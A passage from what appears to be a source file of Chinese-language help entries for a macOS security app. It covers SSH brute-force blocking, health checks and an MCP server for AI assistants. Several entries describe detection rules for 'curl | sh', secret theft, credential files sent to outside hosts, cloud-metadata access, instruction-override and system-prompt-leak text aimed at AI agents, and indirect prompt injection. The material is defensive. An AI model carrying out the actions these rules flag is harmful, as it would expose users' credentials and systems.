                recommendation: "没有按IP的许可清单，封锁会在10分钟后自动解除。如果您在家庭或公司环境中定期运行合法的扫描工具(资产清点、漏洞扫描等)，建议在其运行期间关闭自动封锁(仅保留检测/通知)，以避免因误报而反复封锁。"
            ),
            LocalizedEntry(
                id: "feat_ssh_guard",
                title: "SSH 暴力破解检测与封锁 (Pro)",
                summary: "仅在远程登录（SSH）开启时读取 sshd 日志，检测在短时间内多次登录失败的来源并通知您。默认会在 1 小时内封锁该来源对 SSH 的新连接（每次重复变为 4 倍，上限 7 天）。仅限 Pro。",
                details: """
                • 工作方式：特权辅助程序通过 `log stream`（统一日志）读取 sshd 的日志行。远程登录关闭的 Mac 不会读取任何内容（每分钟只检查一次服务是否已加载）。日志行中的用户名由攻击者决定，因此特权辅助程序自己不解析这些行，而是交给降低了权限的独立进程解析。来源地址从行的末尾（sshd 自己写入的部分）读取，因此在用户名里写入假地址也无法让第三方被封锁。`logger -t sshd` 等非 sshd 写入的行会被忽略。
                • 计入的失败：`Failed password`、`Invalid user`、认证前断开、`maximum authentication attempts exceeded`。同一次尝试会出现在多行里，不会重复计数；`Failed publickey` 不计入。默认 10 分钟内 6 次。IPv6 按 /64 合并计数。
                • 封锁：通过 pf 规则，仅丢弃对 SSH 端口（22 以及 sshd_config 的 Port）的新连接（SYN）。已建立的会话不会被断开。网关、DNS 和本 Mac 自身的地址不会被封锁。它与端口扫描封锁、VPN 终止开关和端口封锁分开管理，互不破坏。不会启动网络隔离（Air-Gap）。到期的解除由每分钟一次的清理完成，因此最多会延迟约 1 分钟。
                • 排除：排除列表（IP/CIDR）中的来源、当前正通过 SSH 连接的来源、30 天内通过公钥登录成功的来源不会被封锁。在运行着 fail2ban、sshguard 或 DenyHosts 的 Mac 上，封锁交给它们，只做检测和通知。
                • 通知：仅在封锁时，以及多次失败的来源登录成功时（严重级别，不会断开会话）按来源汇总通知。单次失败不会触发通知。登录（Accepted）会连同来源、账户、认证方式和密钥指纹一起记录（最近 200 条），也用作重要系统文件篡改通知的线索。ATT&CK：T1110。
                • 打开方式：菜单栏的“端口与设备监控”→“🔑 SSH 暴力破解检测与封锁 (Pro)”。条件、排除列表以及被封锁来源的列表（可解除）在“SSH 暴力破解封锁设置…”中。启用 Pro 时自动开启（自行关闭的选择会被保留）。MCP：`get_ssh_guard_incidents`（只读）。
                • 限制 SSH 来源（Pro，默认关闭）：在“SSH 暴力破解封锁设置…”的“限制 SSH 来源”中填写允许的 IP 地址或范围（IPv4/IPv6，可用 CIDR，最多 64 行）并启用后，pf 会拒绝不在列表中的来源发往 SSH 端口的新连接（SYN）。已建立的会话不会被断开。本机自身和环回地址即使不写也允许。列表为空，或当前已登录的来源不在列表中时，特权辅助程序会拒绝启用（不信任应用侧的检查）。规则未能载入 pf 时，不会显示为已启用。通过 VPN（如 Tailscale）的连接按来源地址判断，请填写需要的范围（Tailscale 为 100.64.0.0/10）。辅助程序重启和系统重启后状态会恢复，在 sshd_config 中新增 Port 后一分钟内会跟随。不会添加放行（pass）规则，因此不会穿过 VPN 紧急断网开关。它与暴力破解封锁是各自独立的规则，互不影响。Pro 到期后不会自动移除，可随时通过“取消限制”自行解除。
                """,
                recommendation: "如果外出时自己的来源地址会变，请先用公钥登录一次，或把该范围写进排除列表，以免被误封。若已被封锁，可在设置窗口的列表中解除。停用密码认证、只用公钥认证，暴力破解就失去了意义。"
            ),
            LocalizedEntry(
                id: "feat_sensor_pairing",
                title: "RoamSwitch Sensor 配对 (配对码方式, Pro)",
                summary: "管理与同一局域网上的独立产品 “RoamSwitch Sensor”(专用主动审计集线器)之间的相互信任配对。采用由 Sensor 签发配对码的主动配对方式，假定 Sensor 以固定 IP 运行，因此不再使用 mDNS 自动发现。仅限 Pro。",
                details: """
                • 工作原理：生成并持久保存此设备自身的 Ed25519 密钥对。配对时，此设备携带 Sensor 操作者签发的一次性配对码(签发后 10 分钟失效)以及此设备自身的地址/主机名，连接到 Sensor 的 TCP 监听器(端口 50543)。若配对码有效，Sensor 会将此设备的公钥加入其信任列表。
                • 请求审计：配对完成后，可通过「向 Sensor 请求审计」要求 Sensor 执行一次主动审计(可达性验证)。由于 Sensor 是异步生成结果的，此设备侧常驻的特权辅助进程会每隔 5 分钟自动尝试获取结果，最多 5 次。获取到的结果也会保存在此设备上，可在设置界面的「审计结果」列表中查看。
                • 打开方式：菜单栏 → 「端口与设备监控」 → 「🔍 RoamSwitch Sensor 配对…」。显示此设备自身的公钥/地址(附复制按钮)、已配对的 Sensor 列表(取消配对按钮)、配对码输入表单以及审计结果列表。
                • 使用与 Linux 版(`roamswitch-core::sensor_pairing`)相同的 TCP 控制协议——端口 50543、换行分隔 JSON、Ed25519 签名。
                • 通信保护（TLS）：控制 API 通过 TLS 1.3 连接，Sensor 证书仅通过固定其指纹（证书的 SHA-256）来信任（不验证 CA 和主机名）。配对时需手动输入 Sensor 屏幕上显示的指纹（绝不通过网络自动获取）。配对请求通过签名与该指纹及本设备的密钥绑定，因此使用其他证书的中间人会失败。若 Sensor 重新生成证书（tls rotate），连接会被拒绝，需要用 Sensor 屏幕上的新值通过“登记/更新指纹”重新固定（绝不自动更新）。在指纹固定功能出现之前配对的旧 Sensor 仍使用明文通信（窗口中会显示警告）；TLS 失败时不会自动回退到明文。
                """,
                recommendation: "请仅使用确实由您自己设置的 RoamSwitch Sensor 操作界面所签发的配对码。如果被要求输入陌生的配对码，请勿配对——建议向网络管理员核实。"
            ),
            LocalizedEntry(
                id: "feat_security_health_checker",
                title: "Mac 安全综合诊断（评分 & 改进步骤）",
                summary: "检查系统健壮性、网络防御、身份验证与访问控制、端口暴露、恶意软件防护、物理设备防御等方面，并显示 100 分制的评分、等级和改进步骤。免费版即可使用。",
                details: """
                • 系统健壮性：1. FileVault，2. SIP（系统完整性保护），3. Gatekeeper，4. 自动安全更新，5. Apple XProtect，6. 备份（Time Machine 最近一次备份在 7 天内；不检查能否还原）。
                • 网络防御：7. macOS 防火墙，8. 隐身模式，9. Wi-Fi 加密强度，10. ARP 欺骗监视，11. 网关 ARP 固定，12. 代理自动发现 (WPAD / PAC)。
                • 身份验证与访问控制：13. SSH 远程登录设置（是否禁止 root 登录、是否强制密钥认证），14. Sudo 权限提升设置（审计 `NOPASSWD`），15. AI智能体凭据文件。
                • 服务与端口暴露：16. 外部公开端口。
                • 恶意软件与下载保护：17. 网页与邮件保护，18. DNS 威胁防护，19. 钓鱼与恶意链接保护（Safari 的欺诈网站警告）。
                • 物理端口与设备防御：20. 非法 USB / BadUSB 物理端口防护，21. macOS 配件连接保护。
                • 不适用项的处理：受信任网络上的防火墙和隐身模式、远程登录禁用时的 SSH、辅助程序未连接时的 Sudo 审计将标记为 N/A，并从评分计算中排除。
                • 22. 新增的受信任证书（证书颁发机构）（`trust_anchors`，网络防御）：针对用户域和管理员域读取 `security dump-trust-settings`。只有当人、管理员或描述文件设置过时，证书才会带有信任设置，所以列出的证书都是有人添加的；Apple 自带的根证书不计入，信任结果为“deny”（不信任）的证书也不计入。如果新增证书的名称看起来像拦截工具（mitm、proxy、charles、fiddler、burp、portswigger、zscaler、netskope、squid、inspection、sslsplit），该项不合格并列出名称（最多 3 个）。其他新增证书（公司根证书、mkcert 等）作为信息显示，该项合格（如果是你自己设置的就没有问题）。无法读取该命令时，该项为“无法确认”。原因：读取加密通信（包括密码和 API 密钥）的代理，需要 Mac 信任它的证书颁发机构。看不到的内容：应用自带的证书，以及证书是何时添加的；新增的证书出现时也不会通知。检测覆盖：T1553.004（部分）。不会更改任何内容，也不会发送任何内容。
                • 23. 易被利用的漏洞 (已安装的软件)（`package_cve_exposure`，系统健壮性）：检查 Homebrew 软件包和 PHP。将通过 `brew list --versions` 读取的 Homebrew 软件包，与更新程序下发的带签名的已知 CVE 数据（Homebrew 用）以及每天下发的 CISA KEV 列表比对。若 CISA 确认已被利用（KEV）的漏洞，或 EPSS 达到 90% 以上的漏洞，仍留在受影响的版本中，则判为不合格，并显示软件包名和 CVE 编号（状态栏最多 3 个）。风险接受未到期的项目不计入。对于 PHP，读取 Homebrew、MAMP、Herd 和 PATH 中可执行文件的版本，以及 php.ini、FPM 和 Apache 的设置。版本早于修复版本（两个严重漏洞 CVE-2026-109618 和 CVE-2026-109619，修复版本为 8.2.35、8.3.36、8.4.27、8.5.12；8.1 及更早版本没有修复版本），或满足 CVE-2026-115560 的条件（设置为 php_binary 或 php_serialize、应用代码用 ini_set() 切换、upload_progress 已启用，三者同时具备；目前没有修复版本）时判为不合格。mod_php 或启用 upload_progress 等中等及以下的提示不会判为不合格。数据中收录的 Homebrew php 按数据统计，不会重复计算。PHP 可执行文件仅在显示版本时启动。不进行网络通信。结果保留 30 分钟，20 秒内未完成则显示“无法确认”。没有 Homebrew 软件包也没有 PHP 时判为不适用，不计入分数。没有数据时同样显示“无法确认”。无法看到的内容包括：非 Homebrew 安装的 PHP 以外的软件、数据中没有对应条目的漏洞，以及在最新 KEV 列表之后才列入 KEV 的 CVE（详情栏会显示数据版本和 KEV 日期）。PHP 的会话文件由 Web shell 检测规则的扫描读取，不在本项目中。状态栏会显示已安装软件包中数据收录的数量。
                • 24. 通过 Tailscale 的暴露（`overlay_exposure`，网络防御）：这台 Mac 加入 tailnet 时，检查 tailnet 一侧能看到什么。在没有开启 Tailscale 入站阻止（shields up）的情况下，如果有 SSH、文件共享、远程控制、数据库、无认证的 AI 推理服务器等高风险端口在 tailnet 可达的位置监听，则不合格。只统计绑定在通配地址或 tailnet 地址（100.64.0.0/10、fd7a:115c:a1e0::/48）上的监听，只绑定在局域网地址或回环地址上的监听不计入。ngrok 或 cloudflared 与 Tailscale 同时运行时也不合格（按可执行文件名判断）。作为 Exit Node 或 Subnet 路由对外通告，以及 Tailscale SSH，只显示状态，不算不合格。读取的内容是 `tailscale status --json`（只看是否在运行）、`tailscale debug prefs`（只取 ShieldsUp、AdvertiseRoutes、RunSSH 三项，其余丢弃，不记录密钥等）、监听端口列表和正在运行的程序名。不向外部发送任何内容，也不更改任何设置。找不到 Tailscale 或它没有运行时，该项不适用，不计入分数。当高风险端口可达且入站拦截未开启时，还会读取 `tailscale debug netmap`（读取 PacketFilter，即此设备收到的 ACL 规则，以及 Peers（这台 Mac 可见的设备）的数量；Peers 只数个数，不读取内容；输出中的密钥等会被丢弃，也不记录任何内容）。被这些规则限定为特定单个设备的端口会显示为“N 个来源”，不再指出；没有任何规则允许的端口同样不指出。但来源数达到这台 Mac 可见设备的 9 成以上（可见设备至少 5 台）时，视为几乎整个 tailnet 都能访问，仍会指出该端口，并显示“几乎整个 tailnet 都可访问”。这绝不表示 ACL 正确。无法确定地读取规则时（命令不被允许或失败、输出不是预期的 JSON、规则使用通配符、范围或能力），判定与没有 ACL 时相同，端口仍会被指出。不会因为有 macOS 防火墙就判为合格。要阻止入站连接，请运行 `sudo tailscale set --shields-up`（这台 Mac 连向其他设备的连接不受影响）。
                • 25. SNMP 暴露情况（`snmp_exposure`，端口暴露）：读取 macOS 自带的 SNMP 服务（snmpd）的配置。在 /etc/snmp/snmpd.conf 以及 snmpd.conf.d、snmpd.d 中的 *.conf 里，如果有一行仍使用 SNMP 的默认团体名，且没有限制来源和 OID（rocommunity、rwcommunity，或来源为 default 的 com2sec），则不合格。snmpd 正在监听（UDP 161 绑定在非回环地址）时，警告说明其他设备现在就能读取信息；已停止时，警告说明一旦启用就会如此。默认配置只限定了一个 OID，所以合格，且 snmpd 出厂时是禁用的。仅在监听但配置没有问题（例如只用 SNMPv3）时，不判为不合格。只读取配置文件和 `netstat -an -p udp` 的输出，不会启动 snmpd，也不会向外部发送任何通信。团体名不会显示也不会记录。snmpd.conf 里的 include 行不会被跟随。
                • 26. 受信任网络的识别(链路记录)(`trusted_network_identity`，网络防御)：检查当前连接的已登记网络在登记时是否同时记录了链路的加密类型(Open、WPA2 等)。没有记录的旧登记仅凭网关 MAC 被信任，无法察觉冒用相同 MAC、加密更弱的伪造网络，因此不合格。未连接已登记网络时不适用，也不计入评分。在菜单的“已注册网络”中选择“在当前网络上重新登记,以记录链路”即可修复(名称和防护级别不变)。只读取本机上的登记列表和已知的网关 MAC，不会向外部发送任何通信。
                • 27. 容器镜像检查的 Alpine 数据（`container_image_map`，系统健壮性）：检查 MCP 工具 `run_container_image_scan` 用来比对 Alpine 镜像的带签名 Alpine 数据是否已安装。数据由应用每周安装一次。未安装期间，对 Alpine 镜像的回答是“未检查”(`no_map`)，不能理解为“没有发现问题”。未安装 docker 时不适用，也不计入得分。只读取一个本地文件，不向网络发送任何内容，也不运行镜像检查。
                • 等级：100 分 = S，85～99 分 = A，70～84 分 = B，低于 70 分 = C。也可通过 MCP 工具 `get_security_report` 获取。
                • 得分与预设：得分以“最高安全”预设为理想状态来计算。由设置预设切换的保护，开启时计为通过，关闭时计为未通过。已由现有项目检查的保护不会重复计算。需要 Pro 或前提条件未满足的保护不适用。“与预设的差距”一项(`preset_gap`)不计入得分，它列出当前所选预设与“最高安全”之间的差异。较轻的预设得分较低，是正确的行为。
                • 保护的运行状态：按防护项（36 项）列出已开启的保护是否真正在运行的窗口。可从菜单（Mac 安全综合诊断 > 🛡️ 保护的运行状态…）打开，也可用综合诊断报告顶部卡片（摘要和未运行的保护）上的“显示所有保护…”打开。状态共五种：已生效、部分生效、未生效、关闭、仅限 Pro。未运行的保护会显示原因代码（如 `pro_not_active`、`helper_not_connected`、`system_extension_not_approved`）以及说明原因和解决方法的句子；根据原因，还会出现“认证 Pro 版…”“批准助手…”“打开系统设置…”按钮。每 15 秒以及点击“重新确认”时重新读取。在没有 Pro 的 Mac 上，仅因默认值而开启的 Pro 功能显示为“仅限 Pro”，不计为故障。有保护未运行时，菜单顶部还会出现一行“⚠️ 有保护未生效(N 项)。查看原因…”。判定使用与菜单标记、通知和 MCP 的 `get_guard_status` 相同的数据。检测数据的更新停止时（`state_stale`）不发通知，只显示在菜单和这个窗口中。 每一行都会说明这项保护监视什么（作用）以及它在菜单的哪里（位置）。没有运行的行还会显示原因、对检测的影响、状况（哪个输入停了、重启的次数和时间、无法读取的文件名称及原因）、带编号的步骤和可以点击的按钮（打开“完全磁盘访问权限”设置、重新启动此项保护、打开此功能等）。菜单提示和通知也以同样的句子开头（名称、作用、输入、原因、影响）。`get_guard_status` 的 readers 中包含最近一次扫描无法读取的示例（skippedSamples：路径和原因，最多 5 个）。
                • 设置被削弱时的通知（默认开启）：诊断之后，上次合格（或不适用）而现在不合格的设置，用一条通知告知。涵盖 10 项不会自行变化的设置（SSH、sudo、SIP、Gatekeeper、自动更新、XProtect、浏览器的钓鱼防护、配件连接保护、FileVault、备份新旧）。Wi-Fi、ARP、开放端口这类随时变化的内容，以及结果取决于所连网络的防火墙项目不在其内。无法测量的项目不计入。首次诊断只做记录，同一项目 24 小时内不重复，通知关闭期间发生的削弱在重新开启后也不会通知。不会发送任何数据。可用菜单中的“设置被削弱时通知”关闭，状态显示在 `get_guard_status` 的 configRegressionNotice 中。Linux 版有相同功能（由守护进程在每小时的检查之后执行，不区分 Pro）。
                • 保护已停止或变弱的通知(守卫停止、助手或 Endpoint Security 扩展停止、读不到保护状态、共享服务开关切换失败、Tailscale 出口节点离线或路径未受保护):和 Pro 一样,也发给 Free(横幅和通知历史)。相同的文字 10 分钟内不重复,维护时段内保持安静。检测通知不变。
                • 浏览器扩展权限检查(菜单中的“🧩 检查浏览器扩展的权限…”): 读取 Chromium 系浏览器扩展的 manifest.json,按权限的组合分级。debugger 为高;所有网站的访问权限加上 webRequest、cookies、tabs 或 scripting 为中;nativeMessaging、proxy、management,以及之后才请求的强权限为信息。以开发者模式加载的扩展,或从商店以外更新的扩展,会附上注记而不是分级。相对于您标记为已确认的状态,出现新扩展或权限增加时会自动通知(通知为 Pro;仅通知,不会停止任何东西)。不进行网络通信,列表只保留在这台 Mac 内。不读取 Firefox。
                """,
                recommendation: "请定期打开「综合诊断报告」，按照改进步骤处理带 ⚠️ 的项目，保持 A 级以上。"
            ),
            LocalizedEntry(
                id: "feat_autonomous_sentinel",
                title: "后台自主巡查 & ClamAV 病毒库自动更新与定期扫描",
                summary: "每 4 小时在后台更新一次综合诊断、端口、USB 和 XProtect 的状态（所有方案）。Pro 版还会发出评分下降警告、自动更新 ClamAV 病毒库，并每天执行一次定期病毒扫描。",
                details: """
                • 定期诊断（所有方案）：启动约 30 秒后执行，此后每 4 小时执行一次。即使长时间停留在同一网络，也能保持最新的诊断结果。
                • 评分下降警告（Pro）：当评分低于 80 分，或有 4 个以上项目不合格时发出通知。
                • ClamAV 病毒库自动更新（Pro）：静默运行 `freshclam`。
                • 定期扫描（Pro）：每天一次使用 ClamAV 扫描 `~/Downloads`、`~/Desktop`、`~/Library/LaunchAgents`。威胁会被自动隔离并发送严重警报。若无问题，仅发出低调的完成通知。若只检测到 EICAR 测试签名，则不发通知，仅记录到通知历史中。
                """,
                recommendation: "使用 Pro 版时，建议预先安装 ClamAV，病毒库更新和定期扫描将自动进行。"
            ),
            LocalizedEntry(
                id: "feat_simulation_self_test",
                title: "模拟（功能验证）功能",
                summary: "无需发起真实攻击或破坏文件，即可安全测试勒索软件防御、恶意软件检测联动 Air-Gap 以及 Docker 风险检测是否正常工作。",
                details: """
                • 打开方式：菜单「恶意软件防护 (XProtect & ClamAV)」的底部。
                • 🚨 勒索软件防御模拟测试（验证运行）…：按照检测到加密迹象时的相同流程，测试 Air-Gap 隔离和紧急弹窗是否正常工作。不会造成文件损坏等后果。
                • 🚨 恶意软件检测联动 Air-Gap 模拟（功能测试）…：按照 XProtect 实际检测到恶意软件时的相同流程，测试隔离和紧急弹窗。事件中会明确标注「[模拟]」。
                • ⚠️ Docker 风险检测模拟（验证运行）…：测试是否会收到与检测到特权容器时相同的通知。不会访问 Docker。
                • 注意：Air-Gap 类测试会实际暂时阻断网络。请从紧急弹窗中解除（模拟测试按高置信度处理，不会在 10 分钟后自动解除，最长 1 小时后转入降级模式）。
                • 确认下载保护时，也可以使用无害的 EICAR 测试文件（不会发出通知，而是记录到通知历史中）。
                """,
                recommendation: "建议在刚激活 Pro 或更改设置后运行一次模拟，确认通知和 Air-Gap 的运行情况，这样更为安心。"
            ),
            LocalizedEntry(
                id: "feat_privileged_helper",
                title: "特权辅助程序（RoamSwitchHelper·XPC）",
                summary: "PF 防火墙、共享服务、DNS、气隙隔离等需要 root 权限的操作，仅由经过权限分离的 LaunchDaemon 辅助程序通过 XPC 执行。",
                details: """
                • 权限分离：主应用以普通用户权限运行，仅将 pf 规则变更、共享守护进程控制、DNS 设置、ARP 固定、重要文件哈希计算等操作委托给 `RoamSwitchHelper`。
                • 注册：通过 macOS 标准的 SMAppService，作为应用内置的 LaunchDaemon 进行注册。首次使用需在「系统设置」→「通用」→「登录项与扩展」中批准。如果应用不在「应用程序」文件夹中，则无法注册（faq_install_location）。
                • 附属守护进程：还会注册负责气隙隔离故障保护（低置信度 10 分钟后自动解除，高置信度达到上限后转入降级模式）和启动闸门（最多 90 秒）的辅助 LaunchDaemon。
                • 安全验证：XPC 连接时验证代码签名（Team ID），拒绝来自非法进程的调用。
                • 更新后的重新批准：应用会自动尝试切换到新版辅助程序，但 macOS 有时仍会将其置于待批准状态。此时菜单栏图标会变为警告样式，显示「⚠️ 更新后需要重新批准」，并会同时发送通知提醒。
                • 保存状态文件：辅助程序和应用保存的状态文件，先写入同一文件夹中的临时文件，写入磁盘后再替换文件名。保存位置是符号链接时不写入。像应用和 MCP 服务器这样由多个进程更新的文件，会先加锁再读写。同一个键出现两次的 JSON 视为已损坏，不当作空记录。
                """,
                recommendation: "请按照首次启动时的引导批准助手。未批准时，菜单中会显示「⚠️ 批准助手…」。更新后如出现此提示或通知，同样可通过「系统设置」>「通用」>「登录项与扩展」重新批准。"
            ),
            LocalizedEntry(
                id: "feat_mcp_server",
                title: "MCP 服务器集成（AI 助手的访问）",
                summary: "RoamSwitch.app 内置了 MCP（Model Context Protocol）服务器，Claude 等 AI 助手可以查询 Mac 的安全状况。没有任何工具会更改设置、保护级别、端口或设备。只有三个工具会写入内容，而且只写入各自的记录文件。",
                details: """
                • 通信：仅使用本地标准输入输出（stdio）。二进制文件为 `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`。
                • 主要工具（共 43 个）：`get_security_report`（综合诊断）、`verify_security_findings`（重新确认诊断中指出的问题是否仍然存在，只读；用 `change` 区分是已修复还是原本就不适用）、`get_exposed_ports`、`get_guard_status`、`audit_url_safety`、`audit_secrets`、`audit_mcp_configs`（检查 MCP 客户端配置文件中的危险条目（包括读取他人撰写文字的服务器与可执行命令或向外发送数据的服务器同处一份配置，即间接提示注入的前提）；本地、只读；也可在「恶意软件防护」→「🧩 审计 MCP 配置（AI 集成）…」的专用窗口中运行）、`audit_agent_setup`（检查提供给 AI 智能体的指示文件、技能和 OpenClaw 设置中的危险内容，如不可见的 Unicode 字符、指示覆盖、curl | sh、窃取机密的形态；也用同样的规则检查智能体的记忆，并检查已登记项目中的 `.vscode/tasks.json`（打开文件夹时自动运行的任务）和 `.github/workflows`（带机密运行拉取请求的代码、把不可信文字放进脚本、未固定到提交的第三方 Action）；对 Claude Code 的设置（`~/.claude` 以及各已登记项目 `.claude` 文件夹中的 `settings.json` 和 `settings.local.json`），还会检查不经确认就执行一切的权限模式、允许任意命令的过宽许可规则、钩子和被更改的 API 接入点，并指出标记为已确认之后变宽松的设置（删除了禁止规则、增加了宽泛的许可规则或钩子、提高了权限模式、关闭了沙盒）；规则和命令的文字不会出现在结果中；本地、只读；也可在「恶意软件防护」→「🤖 审计 AI 代理的指令文件…」窗口中运行）、`audit_security_logs`、`get_quarantine_status`、`get_notification_history`、`get_canary_status`、`get_port_anomaly_incidents`、`get_ssh_guard_incidents`（SSH 暴力破解记录与最近的 SSH 登录；只读）、`get_runtime_threat_status`、`get_incident_timeline`（遏制事件历史）、`run_container_image_scan`（通过 docker save 读取一个本地 Alpine、Debian 或 Ubuntu 镜像，将其中的软件包与其发行版和版本对应的 CVE 映射比对；没有映射的发行版和版本会回答为未覆盖；不会在镜像内执行任何东西；只读）、`run_container_version_check`（将正在运行的容器的上游版本（nginx 的 NGINX_VERSION）与上游项目公开的安全公告核对；只读取 docker 的输出，其他环境变量会被丢弃；只读）、`get_detection_coverage`（列出 RoamSwitch 能检测和无法检测的攻击手法，只读）、`get_network_history`（网络历史学习）、`get_system_timeline`（每天记录监听端口、Homebrew 软件包和主要配置文件的哈希，并显示变化，只读）、`get_privilege_escalation_paths`（以调用者的身份运行已安装的 PathScope，返回账户提升为 root 的途径，只读）、`get_access_log_report`（以调用者的身份运行已安装的 AccessScope，返回在可读取的网站服务器、SSH 和认证日志中发现的攻击，只读）、`get_link_guard_status`（链接保护的模式、生效位置、允许和额外拦截列表以及最近 7 天的拦截，只读）、`get_vpn_status`（在不受信任网络上使用 VPN 的设置，此处看不到隧道是否真的已连接）、`verify_fim`（对调用者能读取的关键系统文件重新计算哈希，并与已保存的基线比较，只读）、`run_package_cve_scan`、`run_package_cve_scan_languages`、`run_active_vuln_scan`（仅向 127.0.0.1 发送非破坏性探测）、`run_npm_audit_signatures`（与 npm 注册表通信，仅限 Pro 且需主动开启）、`get_app_help`（本知识库）。
                • 进程执行记录（Pro，只读）：`search_exec_events`（搜索启动事件）和 `get_process_tree`（某进程的祖先与后代）。
                • 资源：4 份文档（`roamswitch://docs/features`、`roamswitch://docs/alerts-and-messages`、`roamswitch://docs/settings-guide`、`roamswitch://docs/troubleshooting`）、5 个技能（`roamswitch://skills/<名称>`：供 AI 代理逐步判断端口异常提醒、主动扫描与软件包 CVE 的结果、勒索软件与事件时间线，并收尾结果的流程）和 31 份威胁简报（`roamswitch://threat-briefs/<组织>`：国家级攻击者资料，并对应 RoamSwitch 的相关功能）。共 40 项资源。
                • 其他只读工具：`get_ransomware_entropy_guard_status`（基于熵的批量加密告警，以及您从该防护中排除的程序和文件夹）、`get_browser_credential_watch_status`（其他程序读取浏览器密码和 Cookie 存储的记录，以及您已停止的通知）、`get_sensor_audit_results`（从已配对的 RoamSwitch Sensor 取回的审计结果，不会主动请求审计）、`get_vulnerability_scan_history`（主动扫描的每个探测最近一次在哪个端口运行及其结果）。
                • audit_url_safety 的网络检查：默认情况下，`audit_url_safety` 只在这台 Mac 上分析，不发送任何内容（`networkChecks` 为 `disabled`）。在链接检查窗口（恶意软件防护 →「🔗 手动检查链接…」；默认关闭）中打开「让 AI 工具（MCP 的 audit_url_safety）也检查重定向目标和邮箱的 DNS」后，对 AI 交来的链接会做与该窗口相同的检查：沿重定向发送 HEAD 请求（最多 5 跳，每跳连接 3 秒、传输 3 秒，不读取页面正文，不带 Cookie 和 Referer，不经过代理）、读取 TLS 证书的起始日期，以及对邮箱地址查询 MX、SPF、DMARC。它绝不连接环回、私有、链路本地、CGNAT、唯一本地或云元数据地址（重定向到这些地址时会停止追踪，并由 `redirectBlockedReason` 说明原因），并限制为每分钟 10 次、URL 最长 2048 个字符、每次调用 30 秒。由于地址由 AI 决定，URL 本身就可能送达其中所指的主机，只有在您接受这一点时才打开。
                • 暂停的进程与已停止的列表：`get_canary_status` 还会列出检测之后由辅助程序保持暂停的进程（`pausedProcesses`：PID、名称、路径、暂停时间、原因和解除方法）。该列表仅 root 可读，因此由正在运行的 RoamSwitch 应用（Pro）回答；应用没有回答时，`available` 为 false，空列表并不表示没有暂停的进程。`get_guard_status`（`ransomwareEntropyGuard` 条目）和 `get_ransomware_entropy_guard_status` 会显示您从勒索软件防护中排除的程序和文件夹（`userExcludedFolders`），`get_guard_status` 还会显示您为周期性通信和浏览器凭据访问停止的通知（`userExclusions`）。这些都是只读的：修改要在应用中输入管理员密码进行，不能通过 MCP 完成。读取不了的列表会明确标出（`unreadable`、`userExclusionsUnreadable`、`userExcludedFoldersUnreadable` 为 true），这与空列表不同。
                • 调用记录：每次 `tools/call` 都会记入 `~/Library/Application Support/RoamSwitch/mcp_tool_call_log.jsonl`（权限 0600，保留最新 2000 次）：时间、工具名、参数名（不记录值）、调用如何结束以及耗时。从未结束的调用保持为 `started`。其中的内容不会发送到任何地方。
                • 语言：回答遵循应用的语言设置。`get_app_help` 可通过 `language` 参数（ja / en / zh-Hans / zh-Hant / ko / de / fr / es / it / pt-PT）指定语言。
                • 会写入本地状态的工具：`run_active_vuln_scan`（把结果追加到本地扫描历史）、`audit_security_logs`（更新日志模式基准和通知历史；定期日志审计运行期间不更新）、`run_npm_audit_signatures`（npm 会写入自己的缓存和日志）会写入本地状态，因此它们的 MCP 只读提示为否。它们都不会更改设置或保护级别。
                • audit_mcp_configs: MCP 服务器的 env 中如果有让通信经由代理的设置（HTTP_PROXY, HTTPS_PROXY, ALL_PROXY）、让其信任额外证书颁发机构的设置（NODE_EXTRA_CA_CERTS, SSL_CERT_FILE, SSL_CERT_DIR, REQUESTS_CA_BUNDLE, CURL_CA_BUNDLE, GIT_SSL_CAINFO）或关闭证书校验的设置（NODE_TLS_REJECT_UNAUTHORIZED=0），也会指出（traffic_interception_env，严重度 medium）。不会显示值，代理只显示 host。这也可能是正确的公司代理设置，提示文字中也会这样说明。
                • 安全设计：由于没有任何工具能更改设置或保护级别，即使 AI 因提示注入而被滥用，也无法更改保护级别或隔离端口等。
                • 对形似指令的文字的检测，现在还覆盖要求列出工具、或泄露 API 密钥、令牌、环境变量的请求（system-prompt-leak），要求确认或回答“你有权限”的自我证明请求（authority-claim），以及要求报告“安全”“没有威胁”“已解决”的指令（instruction-override）。类别的种类没有增加。
                • AI 代理配置的变更检测：与您按下“将此状态标记为已确认”时的基准进行比较的后台通知。仅限 Pro 版，没有基准时不运行。状态显示在审计窗口和 `get_guard_status` 的 agentSetupWatch 中（原因 no_baseline 或 pro_not_active）；没有基准时，审计窗口会提示按下按钮后才会开始。变化的文件和内容（新增、MCP 服务器定义变更、设置变宽松）用一条通知告知，同一变更不会重复。可用菜单中的“AI 智能体设置变更时自动通知 (Pro)”关闭（默认开启）。已确认的状态位于这台 Mac 的账户中，因此以同一用户运行的智能体可以改写。不会发送任何数据。Linux 版有相同功能（由守护进程执行，不区分 Pro）。
                • audit_mcp_configs 新增的指摘：配置中没有认证设置的其他主机上的 https 服务器（remote_no_auth，medium；客户端在连接时用 OAuth 登录则没有问题），以及启动时在所有网络接口上监听的服务器（`--host 0.0.0.0` 等；mcp_wide_bind，high）。
                • SARIF：`audit_mcp_configs`、`audit_agent_setup`、`run_active_vuln_scan`、`run_package_cve_scan`、`run_package_cve_scan_languages` 在指定 `format: "sarif"` 时也以 SARIF 2.1.0 格式返回。
                • get_system_timeline：返回应用每天记录一次的监听端口、Homebrew 软件包和主要配置的哈希（最多 90 天），以及它们之间的差异。`since` 可指定 `yyyy-MM-dd` 或 `7d`。配置内容既不保存也不输出。相当于 Linux 版的 `roamswitch timeline --since`。
                • AI 编程代理的执行前检查(agent-check): 在 Claude Code 的 PreToolUse 钩子中调用 `RoamSwitchMCPServer agent-check`,会在工具运行前检查目标地址。云元数据地址(169.254.169.254 等)返回 deny;同一次调用中既有凭据文件(.ssh、.aws、.env 等),又有这台 Mac 网络之外的目标时返回 ask。回环地址、私有地址和没有可报告内容的调用不输出任何内容并以退出码 0 结束,因此代理自身的权限确认照常起作用。`--print-hook-config` 只显示可粘贴的设置示例,不会修改设置。这是检测的辅助,不是拦截的墙:脚本文件内部、变量、命令替换、拆开指定的命令和 base64 都看不到,不解析名称,也不连接网络。记录(`~/Library/Application Support/RoamSwitch/agent_check_log.jsonl`)只保留工具名和原因键,不保留值。
                """,
                recommendation: "配置步骤请参见 faq_mcp_setup。可以用自然语言提问，例如「这台 Mac 现在安全吗？」「这个通知是什么意思？」。"
            ),
            LocalizedEntry(
                id: "feat_license_pro_tier",
                title: "Pro 永久许可证（一次性买断·最多 2 台）",
